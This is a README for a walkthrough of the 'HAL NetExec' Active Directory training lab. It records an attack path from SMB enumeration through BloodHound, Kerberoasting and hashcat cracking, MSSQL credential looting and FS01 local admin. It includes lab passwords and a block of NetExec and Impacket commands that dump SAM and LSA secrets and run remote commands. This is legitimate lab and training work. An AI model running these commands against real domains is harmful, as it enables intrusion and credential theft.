<div align="center">

<img src="assets/screenshots/01-original-live-session.png" alt="Original live Kali terminal from the JHT HAL NetExec lab showing NetExec output against FS01" width="920"/>

# HAL – NetExec — JHT Walkthrough

**SMB enumeration → BloodHound → Kerberoasting → MSSQL → FS01 administrator → impersonation checkpoint**

[![Platform](https://img.shields.io/badge/PLATFORM-Just%20Hacking%20Training-7c3aed?style=for-the-badge)](https://www.justhacking.com/hackalong/hal-netexec/)
[![Lab](https://img.shields.io/badge/LAB-HAL%20NetExec-f59e0b?style=for-the-badge)](https://learn.justhacking.com/courses/b6ce7e4c-5748-4272-b776-c400481791f6)
[![Domain](https://img.shields.io/badge/DOMAIN-netexec.lab-0ea5e9?style=for-the-badge)](#)
[![Progress](https://img.shields.io/badge/PROGRESS-lesson%2021%20of%2026%20%C2%B7%20callback%20blocked-f59e0b?style=for-the-badge)](#lesson-status)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Domain:** `netexec.lab` · **DC01:** `10.1.91.233` · **FS01:** `10.1.131.22` · **SQL01:** `10.1.175.26`  
**Attacker:** Kali Linux VPN `10.200.154.2`  
**Date:** 2026-12-30 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](WALKTHROUGH.md) · [🧭 Reproduction Guide](Guide.md) · [✅ Answers](answers.txt) · [📄 Plain-text Walkthrough](HAL-NetExec_Walkthrough.txt) · [🗂 Evidence](evidence/)

</div>

---

> **Lab-only data:** every account, password, hash, and BloodHound export in this repository belongs to an isolated, authorized JHT training lab. Do not reuse them anywhere else.

## Answers at a Glance

| Lesson | Question | Answer | Source |
|---:|---|---|---|
| 14 | Which user is Kerberoastable? | `sqlsvc` | BloodHound ZIP: `MSSQLSvc/fs01.netexec.lab:1433` |
| 16 | Cracked plaintext password? | `letme1n` | Hashcat mode 13100 |
| 18 | Non-default interesting database? | `users` | `enum_db` in `impacket-mssqlclient` |
| 18 | Table inside that database? | `credentials` | `SELECT name FROM sys.tables` |
| 18 | Newly compromised user? | `benjaminm` | Row in `users.dbo.credentials` |
| 19 | Domain group of the new user? | `FSAdmins` | LDAP `memberOf` and BloodHound `groups.json` |
| 21 | Username logged in from the domain controller? | `johna` | LDAP/BloodHound: Domain Admin; FS01 LSA dump: cached domain credential `DCC2` for `johna`. Live `--loggedon-users` showed only `FS01$` at capture time |

## Lesson Status

| Lessons | Status |
|---|---|
| 1–5 | Orientation and lab setup — complete |
| 6–10 | Host discovery, SMB shares, users, credential validation — complete |
| 11–13 | BloodHound startup, skipped DNS setup, data collection — complete |
| 14–20 | Kerberoasting, Hashcat, MSSQL, `benjaminm`, FS01 admin — complete |
| 21 | Impersonating an Admin — **answer `johna`; no active token to impersonate** |
| 22–26 | Payload, listener, hosting, callback, win — **not executed; no active admin session** |

## Attack Path

```mermaid
flowchart LR
    A["johnh:plzsubscribe<br/>SMB user description"] --> B["FS01 shares<br/>Everyone · Secret"]
    B --> C["BloodHound collection<br/>33 cert templates · 1 CA"]
    C --> D["sqlsvc SPN<br/>MSSQLSvc/fs01.netexec.lab:1433"]
    D --> E["TGS-REP hash<br/>Kerberoast"]
    E --> F["hashcat -m 13100<br/>sqlsvc:letme1n"]
    F --> G["SQL01 MSSQL<br/>10.1.175.26:1433"]
    G --> H["users.dbo.credentials<br/>benjaminm:w5gzI6&xx%aBqZC^GZ"]
    H --> I["FSAdmins<br/>local admin on FS01"]
    I --> J["FS01 Pwn3d!<br/>SAM dumped"]
    J --> K["FS01 LSA secrets<br/>johna DCC2 cached credential"]
    K --> L["Lesson 21 answer: johna<br/>Domain Admins"]
```

## Credentials Matrix

| User | Password | Access / Source |
|---|---|---|
| `johnh` | `plzsubscribe` | Domain user; password leaked in SMB `description` |
| `sqlsvc` | `letme1n` | Kerberoasted and cracked; valid MSSQL login on SQL01 |
| `benjaminm` | `w5gzI6&xx%aBqZC^GZ` | Plaintext in `users.dbo.credentials`; `FSAdmins`; local admin on FS01 |
| `johna` | Not recovered | Domain Admin; lesson 21 answer via cached `DCC2` on FS01. No active interactive session observed for token impersonation |

## Hosts

| Host | IP | Role | Notes |
|---|---|---|---|
| Kali | `10.200.154.2` | Attacker | NetExec, Impacket, Hashcat, BloodHound CE |
| DC01 | `10.1.91.233` | Domain Controller | DNS 53, LDAP 389, SMB 445; signing enabled; null auth enabled |
| FS01 | `10.1.131.22` | File Server | SMB 445; signing disabled; null auth enabled |
| SQL01 | `10.1.175.26` | SQL Server | MSSQL 1433; SQL Server 2016 / 2022 RTM 16.0.1000 |
| ADCS01 | `adcs01.netexec.lab` | Enterprise CA host | Named in BloodHound ADCS data; not in the original three-host map |

## BloodHound Findings

| Finding | Evidence |
|---|---|
| Domain Admins members | `johna`, `Administrator` |
| FSAdmins member | `benjaminm` |
| Kerberoastable accounts | `sqlsvc` (`MSSQLSvc/fs01.netexec.lab:1433`); `krbtgt` is disabled |
| FS01 local Administrators | `Administrator`, `NETEXEC\Domain Admins`, `NETEXEC\FSAdmins` |
| Sessions in ZIP | FS01, SQL01 and DC01 all have zero collected sessions |
| FS01 cached domain credentials | `labadmin`, `benjaminm`, and `johna` DCC2 hashes in LSA secrets |
| LocalAdmins in ZIP | Not populated/null; no BloodHound `AdminTo` edges from this export |
| ADCS | 33 templates, 1 Enterprise CA (`NETEXEC-ADCS01-CA@NETEXEC.LAB`) |
| ESC paths | **None confirmed.** Some templates set `EnrolleeSuppliesSubject`, but enrollment rights were not validated with Certipy |

## Screenshots

<table>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/01-original-live-session.png" alt="Original live desktop screenshot of the lab terminal during FS01 enumeration"/>
      <br/><sub><b>Original live session</b> — native desktop capture of the Kali terminal during FS01 enumeration.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/02-kerberoast-and-crack-rendered.png" alt="Rendered screenshot of the sqlsvc Kerberoast and Hashcat crack output"/>
      <br/><sub><b>Kerberoast → letme1n</b> — rendered from the saved transcript; not a native screen capture.</sub>
    </td>
  </tr>
  <tr>
    <td width="50%" valign="top">
      <img src="assets/screenshots/03-fs01-foothold-rendered.png" alt="Rendered screenshot of FS01 foothold, local Administrators, logged-on users and SAM dump"/>
      <br/><sub><b>Owning FS01</b> — `Pwn3d!`, local Administrators, only `FS01$` logged on, SAM hashes.</sub>
    </td>
    <td width="50%" valign="top">
      <img src="assets/screenshots/04-mssql-dump-rendered.png" alt="Rendered screenshot of SQL01 users database credentials table"/>
      <br/><sub><b>MSSQL data dump</b> — `users` database → `credentials` table → `benjaminm`.</sub>
    </td>
  </tr>
</table>

The native captures are labelled **original**. The remaining images are rendered from the saved raw transcripts and are labelled **rendered** so they are not mistaken for native screenshots.

## Key Findings

| # | Finding | Impact |
|---:|---|---|
| 1 | Password in SMB user description | Initial domain credentials without cracking |
| 2 | Over-permissive FS01 shares (`Secret`, `Everyone`) | Any domain user can read sensitive share names and `note.txt`; `benjaminm` gets write access |
| 3 | Weak Kerberoastable service password | `sqlsvc` TGS-REP cracked to `letme1n` |
| 4 | Plaintext credentials in SQL application database | `benjaminm` domain credentials recovered |
| 5 | `FSAdmins` is local admin on FS01 | `benjaminm` becomes local administrator on FS01 |
| 6 | Cached Domain Admin credential (`johna` DCC2) left on FS01 | Offline cracking or token impersonation if the admin logs on; no active session was present during the callback attempt |
| 7 | ADCS surface not validated | 33 templates and 1 CA collected, but no ESC is claimed without Certipy evidence |

## Hero Commands

```bash
# Initial SMB discovery
nxc smb 10.1.91.233 10.1.131.22 10.1.175.26
nxc smb 10.1.91.233 -u '' -p '' --users
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --shares
nxc smb 10.1.131.22 -u 'johnh' -p 'plzsubscribe' --share Secret --dir

# BloodHound and Kerberoasting
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --bloodhound --collection All --dns-server 10.1.91.233
nxc ldap 10.1.91.233 -u 'johnh' -p 'plzsubscribe' --kerberoasting ./kerberoastable.txt
hashcat -m 13100 kerberoastable.txt /usr/share/wordlists/rockyou.txt

# SQL01
nxc mssql 10.1.175.26 -u 'sqlsvc' -p 'letme1n'
impacket-mssqlclient netexec.lab/sqlsvc:letme1n@10.1.175.26 -windows-auth

# FS01
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' -X 'net localgroup Administrators'
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --loggedon-users
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --sam
nxc smb 10.1.131.22 -u 'benjaminm' -p 'w5gzI6&xx%aBqZC^GZ' --lsa
```

## References

- [JHT — HAL – NetExec](https://www.justhacking.com/hackalong/hal-netexec/)
- [JHT course — HAL – NetExec Training Lab](https://learn.justhacking.com/courses/b6ce7e4c-5748-4272-b776-c400481791f6)
- [John Hammond — How Hackers Compromise BIG Networks (with NetExec)](https://www.youtube.com/watch?v=3SQMZzb4CnM)
- [NetExec Wiki](https://www.netexec.wiki/)
- [BloodHound documentation](https://bloodhound.specterops.io/)

This repository contains original notes and captures. It does not redistribute JHT’s lesson screenshots or course text.
